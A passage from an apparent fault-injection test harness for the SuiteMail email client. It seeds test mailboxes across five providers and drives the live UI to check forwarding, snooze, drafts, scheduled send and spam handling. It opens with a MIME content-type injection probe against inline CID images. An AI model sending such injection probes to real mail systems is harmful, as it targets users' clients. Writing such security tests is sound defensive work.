        messageId: `<wave40a-${tag}@wave40.test>`,
        textBody: "Wave 40A inline CID MIME type injection test.",
        htmlBody: `<p>Wave 40A CID MIME injection probe</p><img id="wave40-cid-img" src="cid:${cid}" alt="logo" />`,
        attachments: [
          {
            filename: "logo.png",
            contentType: maliciousMimeType,
            content: validPng,
            contentId: cid,
            isInline: true,
          },
        ],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailPrimary.providerKind,
        email: gmailPrimary.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `injectedCidMimeProbe=${injectionSubject}`;
    });
  }

  // Step 1B: Inject Wave 40B legitimate inline CID PNG into all 5 providers
  const validCidPlans: Array<{ mb: MailboxSpec; subject: string }> = [];
  for (const mb of primaries) {
    const subject = `Wave40B-InlineCid-${mb.accountId}-${tag}`;
    validCidPlans.push({ mb, subject });
    await safeAttack("wave40-inline-cid-render", mb.accountId, `${mb.providerKind}-inject-valid-cid`, async () => {
      const cid = `wave40-logo-${mb.accountId}-${tag}@wave40.test`;
      const raw = buildMimeMessage({
        from: `Wave 40 Inline CID <inline@wave40.test>`,
        to: [mb.email],
        subject,
        date: new Date(),
        messageId: `<wave40b-${mb.accountId}-${tag}@wave40.test>`,
        textBody: `Wave 40B inline CID image test for ${mb.accountId}.`,
        htmlBody: `<p>Wave 40B inline CID image for ${mb.accountId}</p><img id="wave40-valid-cid" src="cid:${cid}" alt="inline-logo" width="16" height="16" />`,
        attachments: [
          {
            filename: "inline-logo.png",
            contentType: "image/png",
            content: validPng,
            contentId: cid,
            isInline: true,
          },
        ],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `injectedValidCid=${subject}`;
    });
  }

  // Step 2: Sync so SuiteMail ingests all Wave 40 messages
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Step 3A: Open Wave 40A injection probe in live UI & inspect iframe DOM
  if (gmailPrimary) {
    await safeAttack("wave40-cid-mime-injection", gmailPrimary.accountId, "gmail-ui-inspect-cid-injection", async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(
        ep.adminUrl,
        "/fault/ui-inspect-cid-email",
        {
          mode: "injection",
          accountId: gmailPrimary.accountId,
          providerKind: gmailPrimary.providerKind,
          email: gmailPrimary.email,
          subject: injectionSubject,
        },
      );
      if (!res.ok) {
        throw new Error(`UI inspect CID injection failed for ${gmailPrimary.accountId}: ${res.error ?? "unknown error"}`);
      }
      return `inspectedInjection=${injectionSubject}`;
    });
  }

  // Step 3B: Open Wave 40B legitimate inline CID emails in live UI across all 5 providers
  for (const plan of validCidPlans) {
    await safeAttack("wave40-inline-cid-render", plan.mb.accountId, `${plan.mb.providerKind}-ui-inspect-valid-cid`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(
        ep.adminUrl,
        "/fault/ui-inspect-cid-email",
        {
          mode: "valid-cid",
          accountId: plan.mb.accountId,
          providerKind: plan.mb.providerKind,
          email: plan.mb.email,
          subject: plan.subject,
        },
      );
      if (!res.ok) {
        throw new Error(`UI inspect valid CID failed for ${plan.mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      return `inspectedValidCid=${plan.subject}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 41: Live UI Forward Attachment Content Preservation (All 5 Providers).
 *
 * Injects an email with a real non-inline text attachment into INBOX on Gmail, IMAP,
 * Proton, MSGraph, and EWS, opens each email in the live Electron UI, clicks ActionBar's
 * Forward button (`ThreadView.tsx:handleForward`), enters a recipient, and sends.
 *
 * Targets the bug in `src/components/email/ThreadView.tsx:226-244` where `handleForward`
 * maps DB attachment rows into `ComposerAttachment` objects with `content: ""` without
 * ever fetching the attachment bytes — causing `Composer.tsx:566-572` + `emailBuilder.ts`
 * to emit 0-byte empty attachments on every forwarded email while telling the user
 * "Original headers & attachments preserved".
 */
async function runWave41UiForwardAttachmentPreservation(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now().toString(36).slice(-6);
  const primaries = (["gmail", "imap", "proton", "msgraph", "ews"] as const)
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const plans: Array<{
    mb: MailboxSpec;
    subject: string;
    filename: string;
    expectedPayload: string;
    forwardNoteToken: string;
    to: string;
  }> = [];

  // Step 1: Inject an email with a real non-inline attachment into INBOX on all 5 providers
  for (const mb of primaries) {
    const subject = `Wave41ForwardAtt-${mb.accountId}-${tag}`;
    const filename = `wave41-report-${mb.accountId}-${tag}.txt`;
    const expectedPayload = `WAVE41_ATTACHMENT_SECRET_PAYLOAD_${mb.accountId}_${tag}`;
    const forwardNoteToken = `WAVE41_FWD_NOTE_${mb.accountId}_${tag}`;
    const to = `fwd-recipient-${mb.accountId}@wave41.test`;
    plans.push({ mb, subject, filename, expectedPayload, forwardNoteToken, to });

    await safeAttack("wave41-ui-forward-attachment", mb.accountId, `${mb.providerKind}-inject-attachment-email`, async () => {
      const raw = buildMimeMessage({
        from: `Wave 41 Sender <sender@wave41.test>`,
        to: [mb.email],
        subject,
        date: new Date(),
        messageId: `<wave41-${mb.accountId}-${tag}@wave41.test>`,
        textBody: `Please forward the quarterly report file ${filename} to the review team.`,
        attachments: [
          {
            filename,
            contentType: "text/plain",
            content: Buffer.from(expectedPayload, "utf8"),
            isInline: false,
          },
        ],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `injected=${subject}, filename=${filename}, bytes=${Buffer.byteLength(expectedPayload, "utf8")}`;
    });
  }

  // Step 2: Sync so SuiteMail ingests all 5 messages + attachment metadata into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Step 3: Open each email in the live UI, click Forward, fill To + note, and click Send
  for (const plan of plans) {
    await safeAttack("wave41-ui-forward-attachment", plan.mb.accountId, `${plan.mb.providerKind}-ui-forward-send`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-forward-send", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        subject: plan.subject,
        to: plan.to,
        forwardNoteToken: plan.forwardNoteToken,
      });
      if (!res.ok) {
        throw new Error(`UI Forward failed for ${plan.mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-forward-attachment", {
        accountId: plan.mb.accountId,
        subject: plan.subject,
        filename: plan.filename,
        expectedPayload: plan.expectedPayload,
        forwardNoteToken: plan.forwardNoteToken,
      });
      return `forwarded=${plan.subject}, to=${plan.to}, note=${plan.forwardNoteToken}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Final reconciliation sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 42: Live UI Snooze Persistence Under Routine Server-Side Mutations
 *
 * Tests all 5 providers (Gmail, IMAP, Proton, EWS, Graph):
 *   1. Injects a fresh unread INBOX email on each primary account and syncs it into SuiteMail.
 *   2. Opens each email in the live Electron UI, clicks ActionBar -> Snooze -> "Tomorrow morning",
 *      and confirms SQLite enters the snoozed state (is_snoozed=1, SNOOZED label, no INBOX label).
 *   3. Performs a routine non-reply server-side metadata mutation (starring/flagging the message
 *      over each server's real wire protocol — Gmail modify, IMAP/Proton UID STORE +FLAGS (\Flagged),
 *      EWS UpdateItem FlagStatus=Flagged, Graph PATCH flagStatus=flagged).
 *   4. Triggers a reconcile sync and checks via oracle whether sync preserves the snooze state
 *      (is_snoozed=1, SNOOZED label retained, INBOX label NOT resurrected).
 */
async function runWave42UiSnoozeSyncPersistence(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const ts = Date.now();

  const plans: Array<{ mb: MailboxSpec; subject: string }> = [];

  // Step 1: Inject 1 fresh unread INBOX email on each of the 5 primary accounts
  for (const mb of targets) {
    const subject = `Wave42 Snooze Persist ${mb.providerKind} ${ts}`;
    plans.push({ mb, subject });
    await safeAttack("wave42-ui-snooze-sync", mb.accountId, `${mb.providerKind}-inject-snooze-target`, async () => {
      const raw = buildMimeMessage({
        from: `Sender <sender-w42@example.test>`,
        to: [mb.email],
        subject,
        messageId: `<wave42-snooze-${mb.providerKind}-${ts}@example.test>`,
        date: new Date(),
        textBody: `Wave 42 snooze persistence probe for ${mb.accountId}.`,
        htmlBody: `<p>Wave 42 snooze persistence probe for <b>${mb.accountId}</b>.</p>`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `injected=${subject}`;
    });
  }

  // Step 2: Sync so SuiteMail ingests all 5 emails into INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Step 3: Open each email in the live UI and Snooze until "Tomorrow morning"
  for (const plan of plans) {
    await safeAttack("wave42-ui-snooze-sync", plan.mb.accountId, `${plan.mb.providerKind}-ui-snooze`, async () => {
      const res = await adminFaultJson<{ ok: boolean; threadId?: string; error?: string }>(
        ep.adminUrl,
        "/fault/ui-snooze-thread",
        {
          accountId: plan.mb.accountId,
          email: plan.mb.email,
          subject: plan.subject,
        },
      );
      if (!res.ok) {
        throw new Error(`UI Snooze failed for ${plan.mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-snooze", {
        accountId: plan.mb.accountId,
        subject: plan.subject,
      });
      return `snoozed=${plan.subject}, threadId=${res.threadId ?? "?"}`;
    });
  }

  // Step 4: Perform a routine server-side star/flag mutation on each snoozed message over real wire protocol
  await Promise.all(
    plans.map(async ({ mb, subject }) => {
      if (mb.providerKind === "gmail") {
        await safeAttack("wave42-ui-snooze-sync", mb.accountId, "gmail-star-snoozed-msg", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(subject)}`, {
              headers: auth,
            })
          ).json()) as { messages?: Array<{ id: string }> };
          const ids = (listRes.messages ?? []).map((m) => m.id);
          for (const id of ids) {
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${id}/modify`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ addLabelIds: ["STARRED"] }),
            });
          }
          return `starred=${ids.length}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave42-ui-snooze-sync", mb.accountId, "graph-flag-snoozed-msg", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const matching = (listRes.value ?? []).filter((m) => (m.subject ?? "").trim() === subject);
          for (const m of matching) {
            await fetch(`${ep.graphUrl}/v1.0/me/messages/${m.id}`, {
              method: "PATCH",
              headers: auth,
              body: JSON.stringify({ flag: { flagStatus: "flagged" } }),
            });
          }
          return `flagged=${matching.length}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave42-ui-snooze-sync", mb.accountId, "ews-flag-snoozed-msg", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });
          const findXml = await (
            await soap(
              `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderIds></m:FindItem>`,
            )
          ).text();
          const itemIds: string[] = [];
          const msgRegex = /<t:Message>[\s\S]*?<\/t:Message>/g;
          for (const match of findXml.matchAll(msgRegex)) {
            const block = match[0];
            if (!block.includes(`<t:Subject>${subject}</t:Subject>`)) continue;
            const idMatch = block.match(/<t:ItemId Id="([^"]+)"/);
            if (idMatch?.[1]) itemIds.push(idMatch[1]);
          }
          for (const id of itemIds) {
            await soap(
              `<m:UpdateItem ConflictResolution="AlwaysOverwrite"><m:ItemChanges><t:ItemChange><t:ItemId Id="${id}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="item:Flag"/><t:Message><t:Flag><t:FlagStatus>Flagged</t:FlagStatus></t:Flag></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
            );
          }
          return `flagged=${itemIds.length}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
        await safeAttack("wave42-ui-snooze-sync", mb.accountId, `${mb.providerKind}-flag-snoozed-msg`, async () => {
          const searchRes = await runImapScript(host, port, mb.email, mb.secret, [
            `SELECT "INBOX"`,
            `UID SEARCH SUBJECT "${subject}"`,
          ]);
          const searchReply = searchRes[2] ?? "";
          const match = searchReply.match(/^\* SEARCH\s+([0-9 ]+)$/m);
          const uids = match?.[1]
            ? match[1]
                .trim()
                .split(/\s+/)
                .filter((u) => /^\d+$/.test(u))
            : [];
          if (uids.length > 0) {
            await runImapScript(host, port, mb.email, mb.secret, [
              `SELECT "INBOX"`,
              `UID STORE ${uids.join(",")} +FLAGS (\\Flagged)`,
            ]);
          }
          return `flagged=${uids.length}`;
        });
      }
    }),
  );

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Step 5: Final reconciliation sync so all 5 providers ingest the server-side star/flag delta
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));
}

async function runWave43UiScheduledSend(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const ts = Date.now();

  const scheduledIds: string[] = [];

  // Step 1: On each of the 5 primary accounts, open Compose in the live UI and Schedule Send
  for (const mb of targets) {
    const subject = `Wave43 Scheduled Send ${mb.providerKind} ${ts}`;
    const bodyToken = `Wave43-SchedToken-${mb.providerKind}-${ts}`;
    await safeAttack("wave43-ui-scheduled-send", mb.accountId, `${mb.providerKind}-ui-schedule-send`, async () => {
      const res = await adminFaultJson<{ ok: boolean; scheduledId?: string; error?: string }>(
        ep.adminUrl,
        "/fault/ui-schedule-send",
        {
          accountId: mb.accountId,
          email: mb.email,
          to: "recipient-w43@example.test",
          subject,
          bodyText: `Scheduled send verification body. Token: ${bodyToken}`,
        },
      );
      if (!res.ok || !res.scheduledId) {
        throw new Error(`UI Schedule Send failed for ${mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      scheduledIds.push(res.scheduledId);
      await adminFault(ep.adminUrl, "/fault/record-ui-scheduled-send", {
        accountId: mb.accountId,
        subject,
        bodyToken,
        scheduledId: res.scheduledId,
      });
      return `scheduled=${subject}, id=${res.scheduledId}`;
    });
  }

  // Step 2: Advance scheduled_at to past-due (keeping created_at <= now) and wait for SuiteMail's
  // real 60s ScheduledSend background checker to claim and send all 5 due emails.
  if (scheduledIds.length > 0) {
    await safeAttack("wave43-ui-scheduled-send", "all", "make-scheduled-emails-due-and-wait", async () => {
      const res = await adminFaultJson<{ ok: boolean; statuses: Record<string, string>; error?: string }>(
        ep.adminUrl,
        "/fault/make-scheduled-emails-due",
        { scheduledIds },
      );
      if (!res.ok) {
        throw new Error(`make-scheduled-emails-due failed: ${res.error ?? JSON.stringify(res.statuses)}`);
      }
      return `statuses=${JSON.stringify(res.statuses)}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Step 3: Trigger final reconciliation sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));
}

/**
 * Wave 44: Live UI Draft Resume (`openThreadDraft`) -> Edit/Save & Discard Across All 5 Providers.
 *
 * Targets `src/services/draft/openThreadDraft.ts:17-26`:
 *   When opening an existing draft from Drafts view, `openThreadDraft` only recognizes
 *   `imap-${accountId}-*` IDs and otherwise calls `getGmailClient(thread.accountId).listDrafts()`.
 *   On MSGraph and EWS, `getGmailClient()` throws and is silently swallowed, leaving `draftId = null`:
 *     1. Edit & Save/Close (`handleSaveClose` -> `flushAutoSave`): calls `createDraft` instead of
 *        `updateDraft`, duplicating the draft on the server and leaving the unedited original behind.
 *     2. Discard (`handleDiscard`): skips `deleteDraft` on the server because `draftId` is `null`,
 *        only deleting locally via `deleteStoredDraft`, so the discarded draft survives on the server
 *        and resurrects on next sync.
 */
async function runWave44UiDraftResumeLifecycle(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();
  const targets = manifest.mailboxes.filter((mb) =>
    ["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"].includes(mb.accountId),
  );

  const createServerDraft = async (
    mb: ChaosManifest["mailboxes"][number],
    subject: string,
    bodyText: string,
    msgIdSlug: string,
  ): Promise<void> => {
    if (mb.providerKind === "gmail") {
      const raw = buildMimeMessage({
        from: mb.email,
        to: [`recipient-${mb.accountId}@wave44.test`],
        subject,
        date: new Date(Date.now() - 2_000),
        messageId: `<wave44-${msgIdSlug}-${mb.accountId}-${tag}@wave44.test>`,
        textBody: bodyText,
      });
      const res = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
        method: "POST",
        headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" },
        body: JSON.stringify({ message: { raw: raw.toString("base64url") } }),
      });
      if (!res.ok) throw new Error(`Gmail POST /drafts failed: HTTP ${res.status}`);
    } else if (mb.providerKind === "msgraph") {
      const res = await fetch(`${ep.graphUrl}/v1.0/me/messages`, {
        method: "POST",
        headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" },
        body: JSON.stringify({
          subject,
          body: { contentType: "Text", content: bodyText },
          toRecipients: [{ emailAddress: { address: `recipient-${mb.accountId}@wave44.test` } }],
        }),
      });
      if (!res.ok) throw new Error(`Graph POST /me/messages draft failed: HTTP ${res.status}`);
    } else if (mb.providerKind === "ews") {
      const res = await fetch(ep.ewsUrl, {
        method: "POST",
        headers: {
          "Content-Type": "text/xml; charset=utf-8",
          Authorization: `Bearer ${mb.secret}`,
          "X-AnchorMailbox": mb.email,
        },
        body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body><m:CreateItem MessageDisposition="SaveOnly"><m:SavedItemFolderId><t:DistinguishedFolderId Id="drafts"/></m:SavedItemFolderId><m:Items><t:Message><t:Subject>${subject}</t:Subject><t:Body BodyType="Text">${bodyText}</t:Body><t:ToRecipients><t:Mailbox><t:EmailAddress>recipient-${mb.accountId}@wave44.test</t:EmailAddress></t:Mailbox></t:ToRecipients></t:Message></m:Items></m:CreateItem></soap:Body></soap:Envelope>`,
      });
      if (!res.ok) throw new Error(`EWS CreateItem draft failed: HTTP ${res.status}`);
    } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
      const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
      const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
      await imapAppend(
        host,
        port,
        mb.email,
        mb.secret,
        "Drafts",
        ["\\Draft", "\\Seen"],
        buildMimeMessage({
          from: mb.email,
          to: [`recipient-${mb.accountId}@wave44.test`],
          subject,
          date: new Date(Date.now() - 2_000),
          messageId: `<wave44-${msgIdSlug}-${mb.accountId}-${tag}@wave44.test>`,
          textBody: bodyText,
        }),
      );
    }
  };

  // Step 1: Seed 2 drafts per target mailbox (one for edit-save, one for discard)
  const seeded = new Map<string, { editOrig: string; editNew: string; discardOrig: string }>();
  for (const mb of targets) {
    const editOrig = `Wave44EditDraft-${mb.accountId}-${tag}`;
    const editNew = `${editOrig}-EDITED`;
    const discardOrig = `Wave44DiscardDraft-${mb.accountId}-${tag}`;
    await safeAttack("wave44-ui-draft-resume", mb.accountId, `${mb.providerKind}-seed-drafts`, async () => {
      await createServerDraft(mb, editOrig, `Original edit-save body for ${mb.accountId}.`, "edit");
      await createServerDraft(mb, discardOrig, `Original discard body for ${mb.accountId}.`, "discard");
      seeded.set(mb.accountId, { editOrig, editNew, discardOrig });
      return `seeded=${editOrig},${discardOrig}`;
    });
  }

  // Step 2: Sync so SuiteMail ingests all 10 drafts into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Step 3: Resume each draft via Drafts view UI (openThreadDraft) and perform edit-save & discard
  for (const mb of targets) {
    const pair = seeded.get(mb.accountId);
    if (!pair) continue;

    await safeAttack("wave44-ui-draft-resume", mb.accountId, `${mb.providerKind}-ui-edit-save-draft`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-resume-draft", {
        accountId: mb.accountId,
        email: mb.email,
        originalSubject: pair.editOrig,
        action: "edit-save",
        editedSubject: pair.editNew,
      });
      if (!res.ok) {
        throw new Error(`UI edit-save draft failed for ${mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-draft-resume", {
        accountId: mb.accountId,
        scenario: "edit-save",
        originalSubject: pair.editOrig,
        editedSubject: pair.editNew,
      });
      return `edited=${pair.editOrig}->${pair.editNew}`;
    });

    await safeAttack("wave44-ui-draft-resume", mb.accountId, `${mb.providerKind}-ui-discard-draft`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string }>(ep.adminUrl, "/fault/ui-resume-draft", {
        accountId: mb.accountId,
        email: mb.email,
        originalSubject: pair.discardOrig,
        action: "discard",
      });
      if (!res.ok) {
        throw new Error(`UI discard draft failed for ${mb.accountId}: ${res.error ?? "unknown error"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-draft-resume", {
        accountId: mb.accountId,
        scenario: "discard",
        originalSubject: pair.discardOrig,
      });
      return `discarded=${pair.discardOrig}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Step 4: Trigger reconciliation sync so server-side duplicates / surviving discarded drafts flow back into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));
}

/**
 * Wave 45: Live UI Report Spam & Not Spam Lifecycle (ActionBar + Command Palette) Across All 5 Providers.
 *
 * Targets `CommandPalette.tsx` (lines 87-103) which calls `getGmailClient(accountId)` directly instead of
 * `spamThread()` (leaking cross-provider OAuth tokens to Gmail API, silently failing on IMAP/Proton/EWS/Graph,
 * and skipping local SQLite updates even on Gmail), alongside end-to-end ActionBar "Report Spam" & "Not Spam"
 * verification across all 5 providers.
 */
async function runWave45UiSpamLifecycle(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const tag = Date.now();

  const seeded = new Map<
    string,
    { abReportSubject: string; abRescueSubject: string; cpReportSubject: string }
  >();

  // Step 1: Inject 3 fresh INBOX emails per primary account
  for (const mb of targets) {
    const abReportSubject = `Wave45AbReportSpam-${mb.accountId}-${tag}`;
    const abRescueSubject = `Wave45AbNotSpam-${mb.accountId}-${tag}`;
    const cpReportSubject = `Wave45CpReportSpam-${mb.accountId}-${tag}`;

    await safeAttack("wave45-ui-spam-lifecycle", mb.accountId, `${mb.providerKind}-seed-inbox-targets`, async () => {
      const items = [
        { slug: "ab-report", subject: abReportSubject, from: `Spammer AB <spam-ab-${mb.accountId}@wave45.test>` },
        { slug: "ab-rescue", subject: abRescueSubject, from: `False Positive <rescue-ab-${mb.accountId}@wave45.test>` },
        { slug: "cp-report", subject: cpReportSubject, from: `Spammer CP <spam-cp-${mb.accountId}@wave45.test>` },
      ];
      for (const item of items) {
        const raw = buildMimeMessage({
          from: item.from,
          to: [mb.email],
          subject: item.subject,
          messageId: `<wave45-${item.slug}-${mb.accountId}-${tag}@wave45.test>`,
          date: new Date(),
          textBody: `Wave 45 spam lifecycle probe (${item.slug}) for ${mb.accountId}.`,
          htmlBody: `<p>Wave 45 spam lifecycle probe (<b>${item.slug}</b>) for ${mb.accountId}.</p>`,
        });
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: raw.toString("base64"),
        });
      }
      seeded.set(mb.accountId, { abReportSubject, abRescueSubject, cpReportSubject });
      return `seeded=3`;
    });
  }

  // Step 2: Sync so SuiteMail ingests all 15 emails into INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Step 3: Execute Report Spam via ActionBar (on abReport & abRescue) and via Command Palette (on cpReport)
  for (const mb of targets) {
    const trio = seeded.get(mb.accountId);
    if (!trio) continue;

    await safeAttack("wave45-ui-spam-lifecycle", mb.accountId, `${mb.providerKind}-actionbar-report-spam`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string; immediateSqliteLabels?: string[] }>(
        ep.adminUrl,
        "/fault/ui-spam-action",
        {
          accountId: mb.accountId,
          email: mb.email,
          subject: trio.abReportSubject,
          sourceView: "Inbox",
          via: "actionbar",
          action: "report-spam",
        },
      );
      if (!res.ok) throw new Error(`ActionBar Report Spam failed: ${res.error ?? "unknown"}`);
      await adminFault(ep.adminUrl, "/fault/record-ui-spam-action", {
        accountId: mb.accountId,
        via: "actionbar",
        action: "report-spam",
        subject: trio.abReportSubject,
        expectedFolder: "SPAM",
        immediateSqliteLabels: res.immediateSqliteLabels,
      });
      return `abReport=${trio.abReportSubject}, imm=[${(res.immediateSqliteLabels ?? []).join(",")}]`;
    });

    await safeAttack("wave45-ui-spam-lifecycle", mb.accountId, `${mb.providerKind}-actionbar-report-spam-for-rescue`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string; immediateSqliteLabels?: string[] }>(
        ep.adminUrl,
        "/fault/ui-spam-action",
        {
          accountId: mb.accountId,
          email: mb.email,
          subject: trio.abRescueSubject,
          sourceView: "Inbox",
          via: "actionbar",
          action: "report-spam",
        },
      );
      if (!res.ok) throw new Error(`ActionBar Report Spam (rescue setup) failed: ${res.error ?? "unknown"}`);
      return `abRescueSeededInSpam=${trio.abRescueSubject}, imm=[${(res.immediateSqliteLabels ?? []).join(",")}]`;
    });

    await safeAttack("wave45-ui-spam-lifecycle", mb.accountId, `${mb.providerKind}-cmdpalette-report-spam`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string; immediateSqliteLabels?: string[] }>(
        ep.adminUrl,
        "/fault/ui-spam-action",
        {
          accountId: mb.accountId,
          email: mb.email,
          subject: trio.cpReportSubject,
          sourceView: "Inbox",
          via: "command-palette",
          action: "report-spam",
        },
      );
      if (!res.ok) throw new Error(`CommandPalette Report Spam failed: ${res.error ?? "unknown"}`);
      await adminFault(ep.adminUrl, "/fault/record-ui-spam-action", {
        accountId: mb.accountId,
        via: "command-palette",
        action: "report-spam",
        subject: trio.cpReportSubject,
        expectedFolder: "SPAM",
        immediateSqliteLabels: res.immediateSqliteLabels,
      });
      return `cpReport=${trio.cpReportSubject}, imm=[${(res.immediateSqliteLabels ?? []).join(",")}]`;
    });
  }

  // Step 4: Sync so all Report Spam operations settle across servers & SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Step 5: Rescue abRescueSubject from Spam view via ActionBar "Not Spam" across all 5 providers
  for (const mb of targets) {
    const trio = seeded.get(mb.accountId);
